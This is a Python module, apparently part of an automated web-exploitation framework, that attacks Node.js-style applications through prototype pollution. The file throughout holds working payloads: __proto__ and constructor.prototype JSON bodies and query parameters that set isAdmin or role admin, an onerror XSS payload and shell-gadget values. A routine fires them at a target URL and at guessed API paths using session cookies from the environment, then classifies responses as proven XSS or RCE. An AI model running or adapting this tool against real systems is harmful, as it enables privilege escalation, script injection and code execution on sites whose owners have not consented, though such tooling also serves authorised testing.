"""Prototype pollution probes + gadget→XSS/RCE oracles (N41).

JSON / query ``__proto__`` / ``constructor.prototype`` probes under CONFIRM.
Signal: ``prototype_pollution_candidate`` (property echo / merge accept).
U1 Access only with real impact:
  - ``prototype_pollution_xss_proven`` — executable XSS sink from gadget
  - ``prototype_pollution_rce_proven`` — RCE/eval marker from gadget
Echo of ``__proto__`` alone ≠ Access.
"""

from __future__ import annotations

import json
import os
import re
from typing import Any, Callable, Iterable
from urllib.parse import urlencode, urlparse, urlunparse

# Pollution marker never present in clean baselines.
PP_MARKER = "blazar_pp_n41"
PP_XSS_PAYLOAD = f"<img src=x onerror=blazar_pp_xss_{PP_MARKER}>"
PP_RCE_MARKER = f"uid=0(blazar_pp_{PP_MARKER})"

_PROTO_KEYS = ("__proto__", "constructor", "prototype")

_XSS_SINK_RE = re.compile(
    r"(?i)(?:<script[^>]*>|onerror\s*=|onload\s*=|javascript:|"
    rf"blazar_pp_xss_{re.escape(PP_MARKER)})"
)
_RCE_ORACLE_RE = re.compile(
    rf"(?i)(?:\buid=\d+|www-data|{re.escape(PP_RCE_MARKER)}|"
    r"prototype_pollution_rce_proven)"
)
_MERGE_ACCEPT_RE = re.compile(
    rf"(?i)(?:{re.escape(PP_MARKER)}|\"isAdmin\"\s*:\s*true|"
    r"\"admin\"\s*:\s*true|polluted|__proto__)"
)


def build_pollution_payloads(
    *,
    gadget: str = "xss",
) -> list[dict[str, Any]]:
    """JSON bodies that attempt classic recursive-merge pollution."""
    marker = PP_MARKER
    if gadget == "rce":
        evil = {"shell": PP_RCE_MARKER, "outputFunctionName": "console.log"}
    else:
        evil = {"innerHTML": PP_XSS_PAYLOAD, "src": PP_XSS_PAYLOAD, PP_MARKER: True}
    payloads: list[dict[str, Any]] = [
        {"__proto__": {**evil, "isAdmin": True}},
        {"constructor": {"prototype": {**evil, "isAdmin": True}}},
        {"__proto__": {"constructor": {"prototype": {**evil}}}},
        # Nested merge wrappers common in APIs.
        {"user": {"__proto__": {PP_MARKER: True, "role": "admin"}}},
        {"options": {"constructor": {"prototype": {PP_MARKER: True}}}},
    ]
    return payloads


def build_query_pollution_params() -> list[dict[str, str]]:
    return [
        {"__proto__[isAdmin]": "true", f"__proto__[{PP_MARKER}]": "1"},
        {"constructor[prototype][isAdmin]": "true", f"constructor[prototype][{PP_MARKER}]": "1"},
        {f"__proto__[{PP_MARKER}]": PP_XSS_PAYLOAD},
    ]


def classify_pollution_response(
    body: str,
    *,
    baseline: str = "",
    gadget: str = "xss",
) -> dict[str, Any]:
    """Oracle: candidate on merge accept; proven only with XSS/RCE impact."""
    text = body or ""
    base = baseline or ""
    # Strip baseline overlap so echo of request keys alone is weaker.
    if text and text == base:
        return {
            "proven": False,
            "candidate": False,
            "tag": "",
            "note": "prototype pollution — no delta vs baseline",
        }

    rce_hit = bool(_RCE_ORACLE_RE.search(text)) and (
        PP_RCE_MARKER in text or "uid=" in text.lower()
    )
    # Require marker / gadget context so random uid= pages don't false-prove.
    if rce_hit and (PP_MARKER in text or PP_RCE_MARKER in text or gadget == "rce"):
        if PP_RCE_MARKER in text or (
            "uid=" in text.lower() and PP_MARKER in text and "uid=" not in base.lower()
        ):
            return {
                "proven": True,
                "candidate": True,
                "tag": "prototype_pollution_rce_proven",
                "note": (
                    f"prototype_pollution_rce_proven gadget RCE oracle "
                    f"(marker={PP_MARKER})"
                ),
            }

    # Target-affirmed U1 tag language (lab / academy oracles).
    if re.search(r"(?i)prototype_pollution_xss_proven", text):
        return {
            "proven": True,
            "candidate": True,
            "tag": "prototype_pollution_xss_proven",
            "note": (
                "prototype_pollution_xss_proven gadget=innerHTML "
                f"(oracle marker; {PP_MARKER})"
            ),
        }
    if re.search(r"(?i)prototype_pollution_rce_proven", text):
        return {
            "proven": True,
            "candidate": True,
            "tag": "prototype_pollution_rce_proven",
            "note": f"prototype_pollution_rce_proven gadget RCE oracle ({PP_MARKER})",
        }

    xss_hit = bool(_XSS_SINK_RE.search(text)) and (
        PP_MARKER in text or "onerror" in text.lower()
    )
    # Executable sink required — bare __proto__ string echo ≠ XSS.
    if xss_hit and (
        f"blazar_pp_xss_{PP_MARKER}" in text
        or (PP_XSS_PAYLOAD in text and "<img" in text.lower())
    ):
        # Reject HTML-encoded-only if no event-handler form survives.
        if "&lt;img" in text and "onerror=" not in text.lower():
            pass
        else:
            return {
                "proven": True,
                "candidate": True,
                "tag": "prototype_pollution_xss_proven",
                "note": (
                    f"prototype_pollution_xss_proven executable sink "
                    f"(marker={PP_MARKER})"
                ),
            }

    # Candidate: pollution property accepted / reflected without impact.
    if PP_MARKER in text and PP_MARKER not in base:
        return {
            "proven": False,
            "candidate": True,
            "tag": "prototype_pollution_candidate",
            "note": (
                f"prototype_pollution_candidate marker={PP_MARKER} reflected "
                "(echo≠Access; need XSS/RCE gadget)"
            ),
        }
    if _MERGE_ACCEPT_RE.search(text) and any(k in text for k in _PROTO_KEYS):
        # Proto key echo alone → weak candidate only when not in baseline.
        if any(k in text and k not in base for k in _PROTO_KEYS):
            return {
                "proven": False,
                "candidate": True,
                "tag": "prototype_pollution_candidate",
                "note": (
                    "prototype_pollution_candidate __proto__/constructor echo "
                    "(signal≠Access)"
                ),
            }
    return {
        "proven": False,
        "candidate": False,
        "tag": "",
        "note": "no prototype pollution signal",
    }


def evidence_suggests_prototype_pollution(*blobs: str) -> bool:
    joined = "\n".join(blobs or ())
    if not joined:
        return False
    # N64: Node/Express/Next stack alone suggests JSON-merge pollution surface.
    try:
        from blazar_core.nodejs_recipes import evidence_suggests_nodejs_stack

        if evidence_suggests_nodejs_stack(joined):
            return True
    except Exception:  # noqa: BLE001 — fail-open to classic needles
        pass
    return bool(
        re.search(
            r"(?i)(?:__proto__|constructor\.prototype|lodash|jquery\.extend|"
            r"deepmerge|recursive.?merge|JSON\.parse|"
            r"qs\.parse|body-parser|express\.js|x-powered-by:\s*express|"
            r"next\.js|nodejs|node\.js)",
            joined,
        )
    )


def run_prototype_pollution_attack(
    base_url: str,
    *,
    request_fn: Callable[..., tuple[int, str, str]] | None = None,
    environ: dict[str, str] | None = None,
) -> dict[str, Any]:
    """POST JSON + query pollution probes. Returns exploit_engine-shaped dict."""
    env = environ if environ is not None else os.environ
    cookie = (
        str(env.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(env.get("SESSION_COOKIE", "") or "").strip()
    )
    target = (base_url or "").strip()
    parsed = urlparse(target)
    path = parsed.path or "/"
    candidates = [target]
    origin = f"{parsed.scheme}://{parsed.netloc}"
    for suffix in ("/api", "/api/merge", "/api/settings", "/api/user", "/merge", "/settings"):
        u = f"{origin}{suffix}"
        if u not in candidates:
            candidates.append(u)

    _session: Any = None

    def _req(method: str, url: str, **kwargs: Any) -> tuple[int, str, str]:
        nonlocal _session
        if request_fn is not None:
            return request_fn(method, url, **kwargs)
        if _session is None:
            from exploit_engine import HttpSession  # local — avoid import cycle

            _session = HttpSession()
            if cookie:
                _session.set_cookie_header(cookie, domain=parsed.hostname or "")
        if method.upper() == "GET":
            return _session.get(url)
        data = kwargs.get("data")
        ctype = kwargs.get("content_type") or "application/json"
        return _session.request(method, url, data=data, content_type=ctype)

    last_note = "no pollution signal"
    candidate_note = ""
    for url in candidates[:6]:
        st0, body0, _ = _req("GET", url)
        baseline = body0 or ""
        # JSON POST probes.
        for payload in build_pollution_payloads(gadget="xss"):
            raw = json.dumps(payload)
            st, body, _ = _req(
                "POST",
                url,
                data=raw.encode("utf-8") if isinstance(raw, str) else raw,
                content_type="application/json",
            )
            verdict = classify_pollution_response(body or "", baseline=baseline, gadget="xss")
            if verdict.get("proven"):
                return {
                    "success": True,
                    "tag": verdict["tag"],
                    "proof": str(verdict["note"]),
                    "artifacts": {
                        "channel": "json",
                        "status": str(st),
                        "payload": raw[:200],
                        str(verdict["tag"]): "1",
                    },
                    "severity": "high",
                }
            if verdict.get("candidate") and not candidate_note:
                candidate_note = str(verdict["note"])
            last_note = str(verdict.get("note") or last_note)
        # RCE-shaped gadget (still needs oracle).
        for payload in build_pollution_payloads(gadget="rce")[:2]:
            raw = json.dumps(payload)
            st, body, _ = _req(
                "POST",
                url,
                data=raw.encode("utf-8"),
                content_type="application/json",
            )
            verdict = classify_pollution_response(body or "", baseline=baseline, gadget="rce")
            if verdict.get("proven"):
                return {
                    "success": True,
                    "tag": verdict["tag"],
                    "proof": str(verdict["note"]),
                    "artifacts": {
                        "channel": "json_rce_gadget",
                        "status": str(st),
                        str(verdict["tag"]): "1",
                    },
                    "severity": "critical",
                }
        # Query-string pollution.
        for params in build_query_pollution_params():
            probe = urlunparse(
                (
                    parsed.scheme,
                    parsed.netloc,
                    path or "/",
                    "",
                    urlencode(params),
                    "",
                )
            )
            st, body, _ = _req("GET", probe)
            verdict = classify_pollution_response(body or "", baseline=baseline)
            if verdict.get("proven"):
                return {
                    "success": True,
                    "tag": verdict["tag"],
                    "proof": str(verdict["note"]),
                    "artifacts": {
                        "channel": "query",
                        "status": str(st),
                        "probe": probe[:220],
                        str(verdict["tag"]): "1",
                    },
                    "severity": "high",
                }
            if verdict.get("candidate") and not candidate_note:
                candidate_note = str(verdict["note"])
            last_note = str(verdict.get("note") or last_note)

    if candidate_note:
        return {
            "success": False,
            "tag": "prototype_pollution_candidate",
            "proof": candidate_note,
            "artifacts": {"signal_only": "1"},
            "severity": "info",
        }
    return {
        "success": False,
        "tag": "",
        "proof": last_note,
        "artifacts": {},
        "severity": "info",
    }


def n41_prototype_hud(tags: set[str] | None = None) -> dict[str, Any]:
    tagset = {str(t).lower() for t in (tags or set())}
    return {
        "candidate": "prototype_pollution_candidate" in tagset,
        "xss_proven": "prototype_pollution_xss_proven" in tagset,
        "rce_proven": "prototype_pollution_rce_proven" in tagset,
        "echo_is_access": False,
    }


__all__ = [
    "PP_MARKER",
    "PP_RCE_MARKER",
    "PP_XSS_PAYLOAD",
    "build_pollution_payloads",
    "build_query_pollution_params",
    "classify_pollution_response",
    "evidence_suggests_prototype_pollution",
    "n41_prototype_hud",
    "run_prototype_pollution_attack",
]
